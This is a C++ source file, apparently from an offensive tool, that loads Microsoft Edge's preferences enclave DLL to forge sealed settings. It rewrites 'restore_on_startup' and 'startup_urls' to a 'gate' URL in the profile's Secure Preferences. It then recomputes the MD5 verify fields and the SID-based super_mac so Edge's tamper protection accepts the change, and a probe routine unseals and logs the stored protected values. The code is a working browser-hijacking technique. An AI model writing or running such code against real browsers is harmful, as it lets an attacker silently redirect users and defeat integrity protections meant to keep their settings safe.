#include "edge_enclave.h"
#include "json.h"
#include "prefs_io.h"
#include "sha256.h"
#include "utils.h"
#include "hmac_utils.h"

#include <enclaveapi.h>
#include <stdarg.h>

extern "C" int vsnprintf(char* out, size_t cap, const char* fmt, va_list ap);

typedef UINT64 EdgeEnclaveConfig;

typedef struct {
    char* init_name;
} EdgePrefsInitArgs;

typedef struct {
    EdgeEnclaveConfig config_ll;
    BYTE* data_to_seal;
    BYTE* protected_blob;
    DWORD sz_data_to_seal;
    DWORD sz_protected_blob;
} EdgeSealArgs;

typedef struct {
    EdgeEnclaveConfig config_ll;
    BYTE* protected_blob;
    BYTE* unsealed_data;
    DWORD sz_protected_blob;
    DWORD unsealed_size;
    DWORD unsealed_size_max;
} EdgeUnsealArgs;

struct EdgeEnclaveSession {
    LPVOID enclave_addr;
    EdgeEnclaveConfig config_ll;
    LPENCLAVE_ROUTINE seal_fn;
    LPENCLAVE_ROUTINE unseal_fn;
    BOOL ready;
};

static void EdgeLogA(const char* msg) {
    if (!msg) return;
    HANDLE h = GetStdHandle(STD_OUTPUT_HANDLE);
    if (h && h != INVALID_HANDLE_VALUE) {
        DWORD n = (DWORD)StrLen(msg);
        DWORD w = 0;
        WriteFile(h, msg, n, &w, nullptr);
    }
}

static void EdgeLogFmtA(const char* fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    EdgeLogA(buf);
}

static char* DupStrA(const char* s) {
    if (!s) return nullptr;
    SIZE_T n = StrLen(s);
    char* o = (char*)HeapAllocBytes(n + 1);
    if (o) MemCopy(o, s, n + 1);
    return o;
}

static int HexNibble(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}
static BOOL HexDecode(const char* hex, BYTE** out, DWORD* outLen) {
    *out = nullptr;
    if (outLen) *outLen = 0;
    if (!hex || !hex[0]) return FALSE;
    SIZE_T n = StrLen(hex);
    if (n < 2 || (n % 2) != 0) return FALSE;
    DWORD len = (DWORD)(n / 2);
    BYTE* buf = (BYTE*)HeapAllocBytes(len);
    if (!buf) return FALSE;
    for (DWORD i = 0; i < len; i++) {
        int hi = HexNibble(hex[i * 2]);
        int lo = HexNibble(hex[i * 2 + 1]);
        if (hi < 0 || lo < 0) {
            HeapFreeBytes(buf);
            return FALSE;
        }
        buf[i] = (BYTE)((hi << 4) | lo);
    }
    *out = buf;
    *outLen = len;
    return TRUE;
}

static char* HexEncodeUpper(const BYTE* data, DWORD len) {
    if (!data || !len) return nullptr;
    char* out = (char*)HeapAllocBytes((SIZE_T)len * 2 + 1);
    if (!out) return nullptr;
    BytesToHexUpper(data, len, out);
    out[len * 2] = 0;
    return out;
}

static BOOL Md5HexLower(const BYTE* data, DWORD len, char out33[33]) {
    HCRYPTPROV prov = 0;
    HCRYPTHASH hash = 0;
    BYTE digest[16];
    DWORD dlen = 16;
    if (!CryptAcquireContextW(&prov, nullptr, nullptr, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT))
        return FALSE;
    if (!CryptCreateHash(prov, CALG_MD5, 0, 0, &hash)) {
        CryptReleaseContext(prov, 0);
        return FALSE;
    }
    if (!CryptHashData(hash, data, len, 0)) {
        CryptDestroyHash(hash);
        CryptReleaseContext(prov, 0);
        return FALSE;
    }
    if (!CryptGetHashParam(hash, HP_HASHVAL, digest, &dlen, 0)) {
        CryptDestroyHash(hash);
        CryptReleaseContext(prov, 0);
        return FALSE;
    }
    CryptDestroyHash(hash);
    CryptReleaseContext(prov, 0);
    static const char* kHex = "0123456789abcdef";
    for (int i = 0; i < 16; i++) {
        out33[i * 2] = kHex[(digest[i] >> 4) & 0xF];
        out33[i * 2 + 1] = kHex[digest[i] & 0xF];
    }
    out33[32] = 0;
    return TRUE;
}

static BOOL FindEdgePrefsEnclaveDll(WCHAR* out, SIZE_T cap) {
    if (!out || cap < 2) return FALSE;
    const WCHAR* candidates[] = {
        nullptr,
        L"%WINDIR%\\System32\\Microsoft-Edge-WebView\\prefs_enclave_x64.dll",
    };
    WCHAR localApp[MAX_PATH];
    if (ExpandEnvironmentStringsW(L"%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Last Version", localApp,
                                MAX_PATH)) {
        HANDLE hf = CreateFileW(localApp, GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
        if (hf != INVALID_HANDLE_VALUE) {
            char verA[64] = {};
            DWORD rd = 0;
            ReadFile(hf, verA, sizeof(verA) - 1, &rd, nullptr);
            CloseHandle(hf);
            for (DWORD i = 0; i < rd; i++) {
                if (verA[i] == '\r' || verA[i] == '\n') verA[i] = 0;
            }
            WCHAR verW[64];
            MultiByteToWideChar(CP_UTF8, 0, verA, -1, verW, 64);
            static WCHAR appDll[MAX_PATH * 2];
            WStrCopy(appDll, L"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\");
            WStrCat(appDll, verW);
            WStrCat(appDll, L"\\prefs_enclave_x64.dll");
            candidates[0] = appDll;
        }
    }
    for (int i = 0; i < 2; i++) {
        if (!candidates[i]) continue;
        WCHAR path[MAX_PATH * 2];
        if (!ExpandEnvironmentStringsW(candidates[i], path, MAX_PATH * 2)) continue;
        if (FileExists(path)) {
            WStrCopy(out, path);
            return TRUE;
        }
    }
    return FALSE;
}

static BOOL EdgeEnclaveOpen(EdgeEnclaveSession* sess, const char* initName) {
    MemZero(sess, sizeof(*sess));
    if (!initName || !initName[0]) return FALSE;

    WCHAR dllPath[MAX_PATH * 2];
    if (!FindEdgePrefsEnclaveDll(dllPath, MAX_PATH * 2)) {
        EdgeLogA("  [enclave] prefs_enclave_x64.dll not found\r\n");
        return FALSE;
    }

    ENCLAVE_CREATE_INFO_VBS create_info = {};
    create_info.Flags = 0;
    create_info.OwnerID[0] = 1;

    LPVOID enclave_addr = CreateEnclave(
        GetCurrentProcess(), nullptr, 0x10000000, 0, ENCLAVE_TYPE_VBS, &create_info,
        sizeof(create_info), nullptr);
    if (!enclave_addr) {
        EdgeLogFmtA("  [enclave] CreateEnclave failed gle=%lu\r\n", GetLastError());
        return FALSE;
    }

    if (!LoadEnclaveImageW(enclave_addr, dllPath)) {
        EdgeLogFmtA("  [enclave] LoadEnclaveImageW failed gle=%lu\r\n", GetLastError());
        return FALSE;
    }

    ENCLAVE_INIT_INFO_VBS init_info = {};
    init_info.Length = sizeof(init_info);
    init_info.ThreadCount = 1;
    if (!InitializeEnclave(GetCurrentProcess(), enclave_addr, &init_info, sizeof(init_info), nullptr)) {
        EdgeLogFmtA("  [enclave] InitializeEnclave failed gle=%lu\r\n", GetLastError());
        return FALSE;
    }

    LPENCLAVE_ROUTINE init_fn =
        (LPENCLAVE_ROUTINE)GetProcAddress((HMODULE)enclave_addr, "Init");
    sess->seal_fn = (LPENCLAVE_ROUTINE)GetProcAddress((HMODULE)enclave_addr, "SealSettings");
    sess->unseal_fn = (LPENCLAVE_ROUTINE)GetProcAddress((HMODULE)enclave_addr, "UnsealSettings");
    if (!init_fn || !sess->seal_fn || !sess->unseal_fn) {
        EdgeLogA("  [enclave] Init/Seal/Unseal export missing\r\n");
        return FALSE;
    }

    EdgePrefsInitArgs init_args = {};
    init_args.init_name = (char*)initName;
    EdgeEnclaveConfig config = 0;
    BOOL ret = CallEnclave(init_fn, &init_args, TRUE, (void**)&config);
    if (!ret || !config) {
        EdgeLogFmtA("  [enclave] Init failed ret=%d gle=%lu\r\n", (int)ret, GetLastError());
        return FALSE;
    }

    sess->enclave_addr = enclave_addr;
    sess->config_ll = config;
    sess->ready = TRUE;
    EdgeLogFmtA("  [enclave] open ok init_name=%s\r\n", initName);
    return TRUE;
}

static void EdgeEnclaveClose(EdgeEnclaveSession* sess) {
    if (!sess) return;
    MemZero(sess, sizeof(*sess));
}

static BOOL EdgeEnclaveSeal(EdgeEnclaveSession* sess, const BYTE* plain, DWORD plainLen, BYTE** outBlob,
                            DWORD* outLen) {
    *outBlob = nullptr;
    *outLen = 0;
    if (!sess || !sess->ready || !plain || !plainLen) return FALSE;

    EdgeSealArgs args = {};
    args.config_ll = sess->config_ll;
    args.data_to_seal = (BYTE*)plain;
    args.sz_data_to_seal = plainLen;
    args.protected_blob = nullptr;
    args.sz_protected_blob = 0;

    DWORD szNeeded = 0;
    if (!CallEnclave(sess->seal_fn, &args, TRUE, (void**)&szNeeded) || !szNeeded) {
        EdgeLogFmtA("  [enclave] Seal(size) failed gle=%lu\r\n", GetLastError());
        return FALSE;
    }

    BYTE* blob = (BYTE*)HeapAllocBytes(szNeeded);
    if (!blob) return FALSE;
    args.protected_blob = blob;
    args.sz_protected_blob = szNeeded;
    if (!CallEnclave(sess->seal_fn, &args, TRUE, (void**)&szNeeded)) {
        HeapFreeBytes(blob);
        EdgeLogFmtA("  [enclave] Seal failed gle=%lu\r\n", GetLastError());
        return FALSE;
    }

    *outBlob = blob;
    *outLen = szNeeded;
    return TRUE;
}

static BOOL EdgeEnclaveUnsealWithCap(EdgeEnclaveSession* sess, const BYTE* blob, DWORD blobLen, DWORD cap,
                                     BYTE** outPlain, DWORD* outLen) {
    *outPlain = nullptr;
    *outLen = 0;
    if (!sess || !sess->ready || !blob || !blobLen || !cap) return FALSE;

    BYTE* plain = (BYTE*)HeapAllocBytes(cap);
    if (!plain) return FALSE;
    MemZero(plain, cap);

    EdgeUnsealArgs args = {};
    args.config_ll = sess->config_ll;
    args.protected_blob = (BYTE*)blob;
    args.sz_protected_blob = blobLen;
    args.unsealed_data = plain;
    args.unsealed_size = cap;
    args.unsealed_size_max = cap;

    DWORD intRet = 0;
    if (!CallEnclave(sess->unseal_fn, &args, TRUE, (void**)&intRet)) {
        HeapFreeBytes(plain);
        return FALSE;
    }

    /* intRet is success/status; actual length is args.unsealed_size after call when <= cap. */
    DWORD n = args.unsealed_size;
    if (!n || n > cap) {
        HeapFreeBytes(plain);
        return FALSE;
    }

    BOOL anyNonZero = FALSE;
    for (DWORD i = 0; i < n; i++) {
        if (plain[i]) {
            anyNonZero = TRUE;
            break;
        }
    }
    if (!anyNonZero) {
        HeapFreeBytes(plain);
        return FALSE;
    }

    *outPlain = plain;
    *outLen = n;
    return TRUE;
}

static BOOL EdgeEnclaveUnseal(EdgeEnclaveSession* sess, const BYTE* blob, DWORD blobLen, BYTE** outPlain,
                              DWORD* outLen) {
    static const DWORD kTryCaps[] = {4, 8, 16, 32, 64, 128, 256, 512, 1024, 2048, 4096};
    for (int i = 0; i < (int)(sizeof(kTryCaps) / sizeof(kTryCaps[0])); i++) {
        if (EdgeEnclaveUnsealWithCap(sess, blob, blobLen, kTryCaps[i], outPlain, outLen))
            return TRUE;
    }
    return FALSE;
}

static void EdgeEnclaveLogHexA(const char* label, const BYTE* data, DWORD len) {
    EdgeLogFmtA("  [enclave] %s len=%lu hex=", label, len);
    for (DWORD i = 0; i < len && i < 64; i++) {
        char pair[3];
        static const char* hx = "0123456789ABCDEF";
        pair[0] = hx[(data[i] >> 4) & 0xF];
        pair[1] = hx[data[i] & 0xF];
        pair[2] = 0;
        EdgeLogA(pair);
    }
    EdgeLogA("\r\n");
}

static BOOL EdgeEnclaveRoundTrip(const char* initName, const BYTE* plain, DWORD plainLen) {
    EdgeEnclaveSession sess = {};
    if (!EdgeEnclaveOpen(&sess, initName)) return FALSE;

    BYTE* blob = nullptr;
    DWORD blobLen = 0;
    if (!EdgeEnclaveSeal(&sess, plain, plainLen, &blob, &blobLen)) {
        EdgeEnclaveClose(&sess);
        return FALSE;
    }

    BYTE* back = nullptr;
    DWORD backLen = 0;
    BOOL ok = EdgeEnclaveUnsealWithCap(&sess, blob, blobLen, plainLen, &back, &backLen);
    BOOL match = ok && backLen == plainLen;
    if (match) {
        for (DWORD i = 0; i < plainLen; i++) {
            if (back[i] != plain[i]) {
                match = FALSE;
                break;
            }
        }
    }
    if (match) {
        EdgeLogFmtA("  [enclave] round-trip ok init=%s plain=%lu blob=%lu\r\n", initName, plainLen,
                    blobLen);
    } else {
        EdgeLogFmtA("  [enclave] round-trip FAIL init=%s\r\n", initName);
        ok = FALSE;
    }

    HeapFreeBytes(blob);
    HeapFreeBytes(back);
    EdgeEnclaveClose(&sess);
    return ok;
}

static char* ReadAccountIdFromSecure(const WCHAR* profilePath) {
    WCHAR* secure = nullptr;
    WCHAR* prefs = nullptr;
    if (!GetPrefsPaths(profilePath, &secure, &prefs)) return nullptr;
    char* text = nullptr;
    if (!PrefsReadUtf8(L"msedge", secure, &text, nullptr)) {
        HeapFreeBytes(secure);
        HeapFreeBytes(prefs);
        return nullptr;
    }
    HeapFreeBytes(secure);
    HeapFreeBytes(prefs);

    JsonValue* root = JsonParse(text);
    HeapFreeBytes(text);
    if (!root) return nullptr;

    JsonValue* edge = JsonObjectGet(root, "edge");
    JsonValue* services = edge ? JsonObjectGet(edge, "services") : nullptr;
    JsonValue* account = services ? JsonObjectGet(services, "account_id") : nullptr;
    char* out = nullptr;
    if (account && account->type == JT_STRING && account->string)
        out = DupStrA(account->string);
    JsonFree(root);
    return out;
}

static void BuildRestorePlain(int restoreOnStartup, BYTE** out, DWORD* outLen) {
    /* ESS plaintext matches JSON number encoding used for session HMAC (e.g. 4 -> '4'). */
    char tmp[16];
    int n = 0;
    unsigned v = (unsigned)restoreOnStartup;
    do {
        tmp[n++] = (char)('0' + (v % 10));
        v /= 10;
    } while (v && n < (int)sizeof(tmp));
    for (int i = 0; i < n / 2; i++) {
        char c = tmp[i];
        tmp[i] = tmp[n - 1 - i];
        tmp[n - 1 - i] = c;
    }
    BYTE* p = (BYTE*)HeapAllocBytes((SIZE_T)n);
    if (!p) return;
    MemCopy(p, tmp, (SIZE_T)n);
    *out = p;
    *outLen = (DWORD)n;
}

static void BuildStartupUrlsPlain(const char* url, BYTE** out, DWORD* outLen) {
    /*
     * Edge ESS startup_urls: JSON array bytes (matches HMAC cleartext encoding).
     * Empty list "[]" seals to 234-byte blob (same envelope size as single URL).
     */
    char buf[2048];
    if (!url || !url[0]) {
        MemCopy(buf, "[]", 3);
    } else {
        /* Minimal JSON string escape for lab URLs (no quotes/backslashes in gate URL). */
        SIZE_T n = 0;
        buf[n++] = '[';
        buf[n++] = '"';
        for (const char* s = url; *s && n + 2 < sizeof(buf); s++) {
            if (*s == '\\' || *s == '"') {
                if (n + 2 >= sizeof(buf)) break;
                buf[n++] = '\\';
            }
            buf[n++] = *s;
        }
        buf[n++] = '"';
        buf[n++] = ']';
        buf[n] = 0;
    }
    DWORD len = (DWORD)StrLen(buf);
    BYTE* p = (BYTE*)HeapAllocBytes(len);
    if (!p) return;
    MemCopy(p, buf, len);
    *out = p;
    *outLen = len;
}

static BOOL PatchSessionEnclaveField(JsonValue* sess, const char* enclaveKey, const char* verifyKey,
                                     const BYTE* blob, DWORD blobLen) {
    char* hex = HexEncodeUpper(blob, blobLen);
    if (!hex) return FALSE;
    JsonObjectSet(sess, enclaveKey, JsonNewString(hex));
    char md5[33];
    if (Md5HexLower(blob, blobLen, md5))
        JsonObjectSet(sess, verifyKey, JsonNewString(md5));
    HeapFreeBytes(hex);
    return TRUE;
}

static BOOL EdgeEnclaveWriteSecureSession(const WCHAR* sid, const WCHAR* profilePath, const char* url) {
    WCHAR* securePath = nullptr;
    WCHAR* prefsPath = nullptr;
    if (!GetPrefsPaths(profilePath, &securePath, &prefsPath)) return FALSE;

    char* text = nullptr;
    if (!PrefsReadUtf8(L"msedge", securePath, &text, nullptr)) {
        HeapFreeBytes(securePath);
        HeapFreeBytes(prefsPath);
        return FALSE;
    }

    JsonValue* root = JsonParse(text);
    HeapFreeBytes(text);
    if (!root) {
        HeapFreeBytes(securePath);
        HeapFreeBytes(prefsPath);
        return FALSE;
    }

    char* accountId = ReadAccountIdFromSecure(profilePath);
    HeapFreeBytes(accountId);

    /* ESS init_name matches ess_kv_states key per pref. */
    EdgeEnclaveSession sessRestore = {};
    EdgeEnclaveSession sessUrls = {};
    if (!EdgeEnclaveOpen(&sessRestore, "restore_on_startup")) {
        JsonFree(root);
        HeapFreeBytes(securePath);
        HeapFreeBytes(prefsPath);
        return FALSE;
    }
    if (!EdgeEnclaveOpen(&sessUrls, "startup_urls")) {
        EdgeEnclaveClose(&sessRestore);
        JsonFree(root);
        HeapFreeBytes(securePath);
        HeapFreeBytes(prefsPath);
        return FALSE;
    }

    BYTE* restorePlain = nullptr;
    DWORD restorePlainLen = 0;
    BYTE* urlsPlain = nullptr;
    DWORD urlsPlainLen = 0;
    BuildRestorePlain(4, &restorePlain, &restorePlainLen);
    BuildStartupUrlsPlain(url, &urlsPlain, &urlsPlainLen);

    BYTE* restoreBlob = nullptr;
    DWORD restoreBlobLen = 0;
    BYTE* urlsBlob = nullptr;
    DWORD urlsBlobLen = 0;
    BOOL okRestore = EdgeEnclaveSeal(&sessRestore, restorePlain, restorePlainLen, &restoreBlob, &restoreBlobLen);
    BOOL okUrls = EdgeEnclaveSeal(&sessUrls, urlsPlain, urlsPlainLen, &urlsBlob, &urlsBlobLen);

    HeapFreeBytes(restorePlain);
    HeapFreeBytes(urlsPlain);
    EdgeEnclaveClose(&sessRestore);
    EdgeEnclaveClose(&sessUrls);

    if (!okRestore || !okUrls) {
        HeapFreeBytes(restoreBlob);
        HeapFreeBytes(urlsBlob);
        JsonFree(root);
        HeapFreeBytes(securePath);
        HeapFreeBytes(prefsPath);
        EdgeLogA("  [enclave] seal failed\r\n");
        return FALSE;
    }

    JsonValue* session = JsonObjectGet(root, "session");
    if (!session) {
        session = JsonNewObject();
        JsonObjectSet(root, "session", session);
    }
    JsonObjectSet(session, "restore_on_startup", JsonNewNumber("4"));
    JsonValue* urlsArr = JsonNewArray();
    JsonArrayPush(urlsArr, JsonNewString(url));
    JsonObjectSet(session, "startup_urls", urlsArr);

    PatchSessionEnclaveField(session, "restore_on_startup_edge_enclave",
                             "restore_on_startup_edge_enclave_verify", restoreBlob, restoreBlobLen);
    PatchSessionEnclaveField(session, "startup_urls_edge_enclave", "startup_urls_edge_enclave_verify", urlsBlob,
                             urlsBlobLen);

    JsonValue* essKv = JsonObjectGet(root, "ess_kv_states");
    if (!essKv) {
        essKv = JsonNewObject();
        JsonObjectSet(root, "ess_kv_states", essKv);
    }
    for (int ki = 0; ki < 2; ki++) {
        const char* key = ki ? "startup_urls" : "restore_on_startup";
        JsonValue* st = JsonObjectGet(essKv, key);
        if (!st) {
            st = JsonNewObject();
            JsonObjectSet(essKv, key, st);
        }
        JsonObjectSet(st, "key", JsonNewString(key));
        JsonObjectSet(st, "decrypt_success", JsonNewBool(1));
        JsonObjectSet(st, "closed_notification", JsonNewBool(0));
        JsonObjectSet(st, "notification_popup_count", JsonNewNumber("0"));
    }

    HeapFreeBytes(restoreBlob);
    HeapFreeBytes(urlsBlob);

    if (sid && sid[0]) {
        char* sidFullUtf8 = WideToUtf8(sid);
        JsonValue* protection = JsonObjectGet(root, "protection");
        JsonValue* macs = protection ? JsonObjectGet(protection, "macs") : nullptr;
        if (sidFullUtf8 && macs) {
            static unsigned char emptySeed = 0;
            char* super = CalcSuperMacFromMacs(macs, sidFullUtf8, &emptySeed, 0);
            if (super) {
                if (!protection) {
                    protection = JsonNewObject();
                    JsonObjectSet(root, "protection", protection);
                }
                JsonObjectSet(protection, "super_mac", JsonNewString(super));
                HeapFreeBytes(super);
            }
        }
        HeapFreeBytes(sidFullUtf8);
    }

    char* serialized = JsonSerialize(root, 1);
    JsonFree(root);
    if (!serialized) {
        HeapFreeBytes(securePath);
        HeapFreeBytes(prefsPath);
        return FALSE;
    }

    BOOL wrote = PrefsWriteUtf8(L"msedge", securePath, serialized);
    HeapFreeBytes(serialized);
    HeapFreeBytes(securePath);
    HeapFreeBytes(prefsPath);
    if (wrote) EdgeLogA("  [enclave] sealed restore=4 + startup_urls\r\n");
    return wrote;
}

BOOL EdgeEnclavePatchStartup(const WCHAR* sid, const WCHAR* profilePath, const char* url) {
    if (!profilePath || !url || !url[0]) return FALSE;
    return EdgeEnclaveWriteSecureSession(sid, profilePath, url);
}

BOOL EdgeEnclaveProbe(const WCHAR* profilePath) {
    WCHAR* securePath = nullptr;
    WCHAR* prefsPath = nullptr;
    if (!GetPrefsPaths(profilePath, &securePath, &prefsPath)) return FALSE;

    char* text = nullptr;
    if (!PrefsReadUtf8(L"msedge", securePath, &text, nullptr)) {
        HeapFreeBytes(securePath);
        HeapFreeBytes(prefsPath);
        return FALSE;
    }
    JsonValue* root = JsonParse(text);
    HeapFreeBytes(text);
    if (!root) {
        HeapFreeBytes(securePath);
        HeapFreeBytes(prefsPath);
        return FALSE;
    }

    JsonValue* session = JsonObjectGet(root, "session");
    JsonValue* encRestore = session ? JsonObjectGet(session, "restore_on_startup_edge_enclave") : nullptr;
    JsonValue* encUrls = session ? JsonObjectGet(session, "startup_urls_edge_enclave") : nullptr;

    EdgeLogA("[enclave-probe] round-trip seal/unseal\r\n");
    EdgeEnclaveRoundTrip("restore_on_startup", (const BYTE*)"4", 1);
    EdgeEnclaveRoundTrip("restore_on_startup", (const BYTE*)"5", 1);
    EdgeEnclaveRoundTrip("startup_urls", (const BYTE*)"[]", 2);
    {
        const char* gate = "http://127.0.0.1:8080/gate";
        char jbuf[256];
        jbuf[0] = '[';
        jbuf[1] = '"';
        SIZE_T jn = 2;
        for (const char* s = gate; *s && jn + 3 < sizeof(jbuf); s++) jbuf[jn++] = *s;
        jbuf[jn++] = '"';
        jbuf[jn++] = ']';
        jbuf[jn] = 0;
        EdgeEnclaveRoundTrip("startup_urls", (const BYTE*)jbuf, (DWORD)jn);
    }

    BOOL anyOpened = FALSE;

    char* accountId = ReadAccountIdFromSecure(profilePath);
    if (accountId && accountId[0]) {
        EdgeLogFmtA("  [enclave-probe] account round-trip init=%s\r\n", accountId);
        EdgeEnclaveRoundTrip(accountId, (const BYTE*)"4", 1);
        EdgeLogFmtA("  [enclave-probe] try unseal account_id=%s\r\n", accountId);
        EdgeEnclaveSession sess = {};
        if (EdgeEnclaveOpen(&sess, accountId)) {
            anyOpened = TRUE;
            if (encRestore && encRestore->type == JT_STRING) {
                BYTE* blob = nullptr;
                DWORD blobLen = 0;
                if (HexDecode(encRestore->string, &blob, &blobLen)) {
                    BYTE* plain = nullptr;
                    DWORD plainLen = 0;
                    if (EdgeEnclaveUnseal(&sess, blob, blobLen, &plain, &plainLen))
                        EdgeEnclaveLogHexA("restore@account", plain, plainLen);
                    else
                        EdgeLogA("  [enclave-probe] restore@account unseal failed\r\n");
                    HeapFreeBytes(plain);
                    HeapFreeBytes(blob);
                }
            }
            EdgeEnclaveClose(&sess);
        }
        HeapFreeBytes(accountId);
    } else {
        HeapFreeBytes(accountId);
    }

    /* Seal sample blobs for header comparison. */
    {
        const char* gate = "http://127.0.0.1:8080/gate";
        BYTE* rp = nullptr;
        DWORD rpl = 0;
        BYTE* up = nullptr;
        DWORD upl = 0;
        BuildRestorePlain(4, &rp, &rpl);
        BuildStartupUrlsPlain(gate, &up, &upl);
        EdgeEnclaveSession sr = {}, su = {};
        if (EdgeEnclaveOpen(&sr, "restore_on_startup") && EdgeEnclaveOpen(&su, "startup_urls")) {
            BYTE *rb = nullptr, *ub = nullptr;
            DWORD rbl = 0, ubl = 0;
            if (EdgeEnclaveSeal(&sr, rp, rpl, &rb, &rbl))
                EdgeEnclaveLogHexA("sealed-restore-head", rb, rbl > 16 ? 16 : rbl);
            if (EdgeEnclaveSeal(&su, up, upl, &ub, &ubl))
                EdgeEnclaveLogHexA("sealed-urls-head", ub, ubl > 16 ? 16 : ubl);
            HeapFreeBytes(rb);
            HeapFreeBytes(ub);
            EdgeEnclaveClose(&sr);
            EdgeEnclaveClose(&su);
        }
        HeapFreeBytes(rp);
        HeapFreeBytes(up);
    }

    struct {
        const char* initName;
        JsonValue* enc;
        const char* label;
    } probes[] = {
        {"restore_on_startup", encRestore, "restore"},
        {"startup_urls", encUrls, "urls"},
    };

    for (int pi = 0; pi < 2; pi++) {
        JsonValue* enc = probes[pi].enc;
        if (!enc || enc->type != JT_STRING) continue;

        EdgeLogFmtA("  [enclave-probe] %s init_name=%s\r\n", probes[pi].label, probes[pi].initName);
        EdgeEnclaveSession sess = {};
        if (!EdgeEnclaveOpen(&sess, probes[pi].initName)) continue;
        anyOpened = TRUE;

        BYTE* blob = nullptr;
        DWORD blobLen = 0;
        if (HexDecode(enc->string, &blob, &blobLen)) {
            BYTE* plain = nullptr;
            DWORD plainLen = 0;
            if (EdgeEnclaveUnseal(&sess, blob, blobLen, &plain, &plainLen)) {
                EdgeEnclaveLogHexA(probes[pi].label, plain, plainLen);
                HeapFreeBytes(plain);
            } else {
                EdgeLogFmtA("  [enclave-probe] %s unseal failed\r\n", probes[pi].label);
            }
            HeapFreeBytes(blob);
        }
        EdgeEnclaveClose(&sess);
    }
    JsonFree(root);
    HeapFreeBytes(securePath);
    HeapFreeBytes(prefsPath);
    return anyOpened;
}
